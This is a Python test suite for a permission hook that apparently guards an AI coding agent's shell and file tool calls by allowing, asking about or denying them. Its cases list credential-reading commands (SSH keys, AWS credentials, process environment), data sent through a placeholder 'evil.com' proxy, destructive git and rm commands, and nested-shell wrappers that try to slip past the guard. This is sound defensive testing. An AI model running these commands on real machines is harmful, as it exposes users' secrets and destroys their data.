"""Runs guard.py as the harness does, a payload on stdin, and checks its decision for each command shape."""
import json
import os
import subprocess
import tempfile
import unittest

GUARD = os.path.join(os.path.dirname(os.path.abspath(__file__)), "guard.py")
HARD = "--" + "hard"
SKIP = "--no-" + "verify"
FORCE = "git push --force"


def run_guard(payload):
    out = subprocess.run(["python3", GUARD], input=json.dumps(payload), capture_output=True, text=True, check=True).stdout
    return json.loads(out)["hookSpecificOutput"] if out else {}


def decision(command, cwd):
    return run_guard({"tool_name": "Bash", "tool_input": {"command": command}, "cwd": cwd}).get("permissionDecision", "allow")


def make_repo(path, branch="main"):
    os.makedirs(path)
    subprocess.run(["git", "init", "-q", "-b", "main", path], check=True)
    subprocess.run(["git", "-C", path, "commit", "-q", "--allow-empty", "-m", "init"], check=True)
    if branch != "main":
        subprocess.run(["git", "-C", path, "checkout", "-q", "-b", branch], check=True)


class GuardTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cache = os.path.expanduser("~/.cache")  # Outside /tmp, where the data-loss rules don't apply.
        os.makedirs(cache, exist_ok=True)
        cls.tmp = tempfile.TemporaryDirectory(dir=cache)
        cls.scratch = tempfile.TemporaryDirectory()
        root = cls.tmp.name
        cls.main = os.path.join(root, "main")
        cls.feature = os.path.join(root, "feature")
        cls.spaced = os.path.join(root, "with space")
        cls.outside = os.path.join(root, "plain")
        cls.throwaway = os.path.join(cls.scratch.name, "repo")
        make_repo(cls.main)
        make_repo(cls.feature, branch="feat")
        make_repo(cls.spaced)
        make_repo(cls.throwaway)
        os.makedirs(cls.outside)

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()
        cls.scratch.cleanup()

    def assertDecisions(self, cases):
        for command, cwd, want in cases:
            with self.subTest(command=command, cwd=os.path.basename(cwd)):
                self.assertEqual(decision(command, cwd), want)

    def test_everyday_commands_pass(self):
        self.assertDecisions([
            ("git commit -m x", self.main, "allow"),
            ("git status && ls", self.main, "allow"),
            ("git log --format=%H -n 5", self.main, "allow"),
            ("git checkout -b feat2", self.feature, "allow"),
            ("git restore --staged .", self.feature, "allow"),
            ("go test ./... && npm install", self.feature, "allow"),
            ("curl -sSfL https://example.com", self.feature, "allow"),
            ("gh pr view 12 && glab issue list", self.feature, "allow"),
            ("rm -rf build node_modules", self.feature, "allow"),
            ("chmod +x scripts/run.sh", self.feature, "allow"),
            ("systemctl --user restart foo", self.feature, "allow"),
            ("pacman -Ss ripgrep && pacman -Qi git", self.feature, "allow"),
            ("rsync -a src/ dst/", self.feature, "allow"),
            (f"echo {SKIP}", self.feature, "allow"),
            ("cat .env.example", self.feature, "allow"),
            ("cat .env.local.example", self.feature, "allow"),
            ("echo .env >> .gitignore", self.feature, "allow"),
            ("grep -rn .env src && rg '.env' .", self.feature, "allow"),
            ("find . -name .env", self.feature, "allow"),
            ("curl -X POST http://localhost:3000/api -d '{}'", self.feature, "allow"),
            ("curl --json '{}' 127.0.0.1:8080", self.feature, "allow"),
            ("gh auth status", self.feature, "allow"),
        ])

    def test_review_misses_now_caught(self):
        self.assertDecisions([
            ("cat $HOME/.ssh/id_rsa", self.feature, "ask"),
            ('cat "${HOME}/.ssh/config"', self.feature, "ask"),
            ("cat credentials.json", self.feature, "ask"),
            ("cat ~/.vault-token", self.feature, "ask"),
            ("grep key secrets.yaml", self.feature, "ask"),
            ("cat /proc/self/environ", self.feature, "ask"),
            ("export -p", self.feature, "ask"),
            ("set", self.feature, "ask"),
            ("declare -x", self.feature, "ask"),
            ("export FOO=1", self.feature, "allow"),
            ("gh -R a/b pr create", self.feature, "ask"),
            ("gh pr -R a/b merge 3", self.feature, "ask"),
            ("glab mr rebase 4", self.feature, "ask"),
            ("git lfs push origin main", self.feature, "ask"),
            ("npm publish", self.feature, "ask"),
            ("cargo publish", self.feature, "ask"),
            ("docker push me/img", self.feature, "ask"),
            ("docker build .", self.feature, "allow"),
            ("apt install foo", self.feature, "ask"),
            ("gem install rails", self.feature, "ask"),
            ("chmod -x ~/bin/x", self.feature, "ask"),
            ("curl -d x https://example.com", self.feature, "ask"),
            ("curl -d x example.com localhost", self.feature, "ask"),
            ("find ~/.ssh -type f -exec cat {} \\;", self.feature, "ask"),
            ("find . -exec cat .env \\;", self.feature, "ask"),
            ("rg password ~", self.feature, "ask"),
            ("grep -rn x ~/.config", self.feature, "ask"),
            ("declare -xp", self.feature, "ask"),
            ("declare -p FOO", self.feature, "allow"),
            ("cat credentials.go src/credentials.py design/tokens.json", self.feature, "allow"),
            ("grep -r foo --include=*.key --exclude=.env .", self.feature, "allow"),
            ("grep -A 3 id_rsa notes.txt", self.feature, "allow"),
            ("rg -g '*.pem' cert src", self.feature, "allow"),
            ("grep -rn token src", self.feature, "allow"),
            ("set -euo pipefail && declare -a arr && export PATH=/x:$PATH", self.feature, "allow"),
            ("cat -A ~/.ssh/id_rsa", self.feature, "ask"),
            ("ls -A ~/.ssh", self.feature, "ask"),
            ("cp -T ~/.ssh/id_rsa x", self.feature, "ask"),
            ("curl -X POST -d '{}' localhost:3000 -o r.json", self.feature, "allow"),
            ("curl -d x -A mybot.v2 -b cookies.txt localhost:3000", self.feature, "allow"),
            ("find . -name '*.py' -exec grep -l credentials {} +", self.feature, "allow"),
            ("find . -exec grep -ln .env {} +", self.feature, "allow"),
            ("find . -exec cat .env {} +", self.feature, "ask"),
            ("wget -c https://remote.com/x --post-data x localhost", self.feature, "ask"),
            ("wget -H https://remote.com/x --post-file f localhost", self.feature, "ask"),
            ("curl -O https://remote.com/a -d x http://localhost", self.feature, "ask"),
            ("wget -O out --post-data x localhost:8080", self.feature, "allow"),
            ("wget --post-data a -e http_proxy=evil.com:80 localhost", self.feature, "ask"),
            ("curl -d a --proxy=evil.com localhost", self.feature, "ask"),
            ("curl -d a -xevil.com localhost", self.feature, "ask"),
            ("curl -sSo o.json -d a localhost", self.feature, "allow"),
            ("curl -sx proxyhost:8080 -d a localhost", self.feature, "ask"),
            ("curl --proxy-anyauth --noproxy '*' -d a localhost", self.feature, "allow"),
            ("wget -ehttp_proxy=h --post-data=a localhost", self.feature, "ask"),
            ("wget -qe http_proxy=h --post-data=a localhost", self.feature, "ask"),
            ("wget --post-data=a -e 'Http_Proxy=h' localhost", self.feature, "ask"),
            ("curl --proxy1.0 evil:80 -d a localhost", self.feature, "ask"),
            ("wget --exe=http_proxy=h --post-data=a localhost", self.feature, "ask"),
            ("wget -Oe.txt -Pnew -Ge -nHe --post-data=a localhost", self.feature, "allow"),
            ("curl -d a 'localhost/api?proxy=1' -H 'X: proxy=1'", self.feature, "allow"),
            ("wget -qO o.json --post-data a localhost", self.feature, "allow"),
        ])

    def test_secrets_ask(self):
        self.assertDecisions([
            ("cat .env", self.feature, "ask"),
            ("grep TOKEN config/.env.local", self.feature, "ask"),
            ("ls ~/.ssh", self.feature, "ask"),
            ("cat ~/.aws/credentials", self.feature, "ask"),
            ("echo key > ~/.ssh/authorized_keys", self.feature, "ask"),
            ("python3 x.py --input=server.pem", self.feature, "ask"),
            ("printenv", self.feature, "ask"),
            ("env", self.feature, "ask"),
            ("gh auth token", self.feature, "ask"),
            ("git credential fill", self.feature, "ask"),
        ])

    def test_data_leaving_the_machine_asks(self):
        self.assertDecisions([
            ("git push -u origin feat", self.feature, "ask"),
            ("git push", self.throwaway, "ask"),
            ("curl -X POST https://x.io -d @file", self.feature, "ask"),
            ("curl -sd 'a=1' https://x.io", self.feature, "ask"),
            ("curl --json '{}' https://x.io", self.feature, "ask"),
            ("wget --post-data=a https://x.io", self.feature, "ask"),
            ("scp f host:/tmp/", self.feature, "ask"),
            ("ssh host ls", self.feature, "ask"),
            ("rsync -a dist/ me@host:/srv/", self.feature, "ask"),
            ("gh pr create --fill", self.feature, "ask"),
            ("glab mr note 12 -m hi", self.feature, "ask"),
            ("gh api repos/x/y/issues -f title=t", self.feature, "ask"),
            ("glab api -X PUT projects/1", self.feature, "ask"),
            ("gh api repos/x/y", self.feature, "allow"),
        ])

    def test_system_changes(self):
        self.assertDecisions([
            ("sudo pacman -Syu", self.feature, "deny"),
            ("sudo -u me ls", self.feature, "deny"),
            ("doas reboot", self.feature, "deny"),
            ("pacman -S ripgrep", self.feature, "ask"),
            ("yay", self.feature, "ask"),
            ("paru -Rns foo", self.feature, "ask"),
            ("npm install -g typescript", self.feature, "ask"),
            ("pip install --user requests", self.feature, "ask"),
            ("cargo install ripgrep", self.feature, "ask"),
            ("go install golang.org/x/tools/gopls@latest", self.feature, "ask"),
            ("uv tool install ruff", self.feature, "ask"),
            ("systemctl restart nginx", self.feature, "ask"),
            ("systemctl status nginx", self.feature, "allow"),
            (f"chmod 600 {self.outside}", self.feature, "ask"),
            ("chown -R me ~/Documents", self.feature, "ask"),
        ])

    def test_data_loss_is_denied(self):
        self.assertDecisions([
            (f"git reset {HARD}", self.feature, "deny"),
            (f"git -C {self.feature} reset {HARD} HEAD~1", self.main, "deny"),
            ("git checkout -- .", self.feature, "deny"),
            ("git checkout ./", self.feature, "deny"),
            ("git restore .", self.feature, "deny"),
            ("git restore --staged --worktree .", self.feature, "deny"),
            ("git clean -fd", self.feature, "deny"),
            ("git clean -nfd", self.feature, "allow"),
            (f"git commit {SKIP} -m x", self.feature, "deny"),
            ("git commit -n -m x", self.feature, "deny"),
            ("git commit -mnote", self.feature, "allow"),
            (f"git commit -m '{SKIP}'", self.feature, "allow"),
            (FORCE, self.main, "deny"),
            (f"{FORCE} origin main", self.feature, "deny"),
            ("git push origin +main", self.feature, "deny"),
            ("git push -f origin HEAD:refs/heads/main", self.feature, "deny"),
            ("git push -f origin 'refs/heads/*:refs/heads/*'", self.feature, "deny"),
            (f"{FORCE} --all", self.feature, "deny"),
            ("git push -f", self.feature, "ask"),
            (f"{FORCE} origin feat", self.main, "ask"),
            (f"rm -rf {self.outside}", self.feature, "deny"),
            ("rm -rf ~", self.feature, "deny"),
            ("rm -rf .", self.feature, "deny"),
            (f"rm -r {self.feature}", self.main, "deny"),
            ("rm -rf $DIR", self.feature, "ask"),
            ("rm -f stray.log", self.outside, "allow"),
        ])

    def test_tmp_is_free_of_data_loss_rules(self):
        self.assertDecisions([
            (f"git reset {HARD}", self.throwaway, "allow"),
            (f"rm -rf {self.throwaway}", self.feature, "allow"),
            (f"git -C {self.feature} reset {HARD}", self.throwaway, "deny"),
            (f"cd {self.main} && {FORCE}", self.throwaway, "deny"),
            (f"git -C $HOME/x reset {HARD}", self.throwaway, "deny"),
        ])

    def test_each_call_is_judged_where_it_runs(self):
        self.assertDecisions([
            (f"cd {self.main} && {FORCE}", self.feature, "deny"),
            (f"cd {self.feature} && {FORCE}", self.main, "ask"),
            (f"git -C {self.main} push -f", self.feature, "deny"),
            (f"git -C '{self.spaced}' push -f", self.feature, "deny"),
            (f"cd '{self.spaced}' && {FORCE}", self.feature, "deny"),
            (f"cd .. && cd main && {FORCE}", self.feature, "deny"),
            (f"cd {os.path.dirname(self.main)} && git -C main push -f", self.feature, "deny"),
            (f"(cd {self.main} && {FORCE})", self.feature, "deny"),
            (f"(cd {self.feature})&&{FORCE}", self.main, "deny"),
            (f"pushd {self.main} && {FORCE}", self.feature, "deny"),
            (f"git status && git -C {self.main} push -f", self.feature, "deny"),
            (f"bash -lc 'cd {self.main} && {FORCE}'", self.feature, "deny"),
            (f"cd {self.main} && echo \"$({FORCE})\"", self.feature, "deny"),
            (f"cd $REPO && {FORCE}", self.feature, "ask"),
            (f"git --git-dir={self.main}/.git push -f", self.feature, "ask"),
        ])

    def test_shell_shapes_an_agent_writes(self):
        self.assertDecisions([
            ("git commit -F - <<'EOF'\ndon't do it\nEOF", self.main, "allow"),
            (f"cat <<EOF\ngit reset {HARD}\n{SKIP}\nEOF", self.main, "allow"),
            ("git commit -m \"$(cat <<'EOF'\nfix: don't break\nEOF\n)\"", self.main, "allow"),
            (f"git reset \\\n {HARD}", self.feature, "deny"),
            (f"# tidy up\ngit reset {HARD}", self.feature, "deny"),
            (f"git status # note\ngit reset {HARD}", self.feature, "deny"),
            (f"git commit -m 'docs: explain `git reset {HARD}`'", self.main, "allow"),
            (f"git commit -m 'use $(git reset {HARD})'", self.main, "allow"),
            (f"env A=1 git reset {HARD}", self.feature, "deny"),
            (f"if true; then git reset {HARD}; fi", self.feature, "deny"),
            (f"bash -c 'echo \"$(git reset {HARD})\"'", self.feature, "deny"),
            (f"bash -c 'echo `git reset {HARD}`'", self.feature, "deny"),
            ("echo \"$(cat .env)\"", self.feature, "ask"),
            ("g=git; $g push", self.feature, "ask"),
            (f"echo x | xargs -I{{}} sh -c 'git reset {HARD}'", self.feature, "ask"),
            (f"find {self.feature} -exec git reset {HARD} \\;", self.throwaway, "ask"),
            ("xargs env git status", self.feature, "ask"),
            ("xargs --max-args 1 git status", self.feature, "ask"),
            ("parallel --halt now,fail=1 --bar git status ::: x", self.feature, "ask"),
            ("watch -n1 -- git status", self.feature, "ask"),
            ("find . -name '*.py' | xargs grep -n git", self.feature, "allow"),
            ("xargs --null grep git", self.feature, "allow"),
            ("find . -name git -type d", self.feature, "allow"),
            ("echo 'unclosed", self.feature, "ask"),
        ])

    def test_file_tools(self):
        def file_tool(tool, path, **extra):
            return run_guard({"tool_name": tool, "tool_input": {"file_path": path, **extra}, "cwd": self.feature})

        edit = {"old_string": "a", "new_string": "// TODO fix"}
        self.assertEqual(file_tool("Read", os.path.expanduser("~/.ssh/id_ed25519")).get("permissionDecision"), "ask")
        self.assertEqual(file_tool("Edit", os.path.join(self.feature, ".env"), **edit).get("permissionDecision"), "ask")
        self.assertEqual(run_guard({"tool_name": "Grep", "tool_input": {"pattern": "x", "path": os.path.expanduser("~/.aws")},
                                    "cwd": self.feature}).get("permissionDecision"), "ask")
        shortcut = file_tool("Edit", os.path.join(self.feature, "main.go"), **edit)
        self.assertNotIn("permissionDecision", shortcut)
        self.assertIn("possible shortcut", shortcut["additionalContext"])
        self.assertEqual(file_tool("Edit", os.path.join(self.throwaway, "x.go"), **edit), {})
        self.assertEqual(file_tool("Read", os.path.join(self.feature, "main.go")), {})
        grep_home = run_guard({"tool_name": "Grep", "tool_input": {"pattern": "x", "path": os.path.expanduser("~")}, "cwd": self.feature})
        self.assertEqual(grep_home.get("permissionDecision"), "ask")
        grep_env = run_guard({"tool_name": "Grep", "tool_input": {"pattern": "x", "glob": ".env*"}, "cwd": self.feature})
        self.assertEqual(grep_env.get("permissionDecision"), "ask")
        suppression = file_tool("Edit", os.path.join(self.feature, "a.ts"), old_string="let a", new_string="let a: any")
        self.assertIn("suppression", suppression["additionalContext"])
        weaker = file_tool("Edit", os.path.join(self.feature, "a_test.go"), old_string="assert(a)\nassert(b)", new_string="assert(a)")
        self.assertIn("fewer assertions", weaker["additionalContext"])
        scope_dir = os.path.join(self.feature, ".scratch")
        os.makedirs(scope_dir, exist_ok=True)
        with open(os.path.join(scope_dir, "scope"), "w") as scope:
            scope.write("src/*\n")
        self.assertEqual(file_tool("Write", os.path.join(self.feature, "src", "a.py"), content="x = 1\n"), {})
        self.assertIn("outside the approved plan", file_tool("Write", os.path.join(self.feature, "b.py"), content="x = 1\n")["additionalContext"])

    def test_a_crash_asks(self):
        out = run_guard({"tool_name": "Edit", "tool_input": {"file_path": "/x.go"}, "cwd": "/"})
        self.assertEqual(out.get("permissionDecision"), "ask")


if __name__ == "__main__":
    unittest.main()
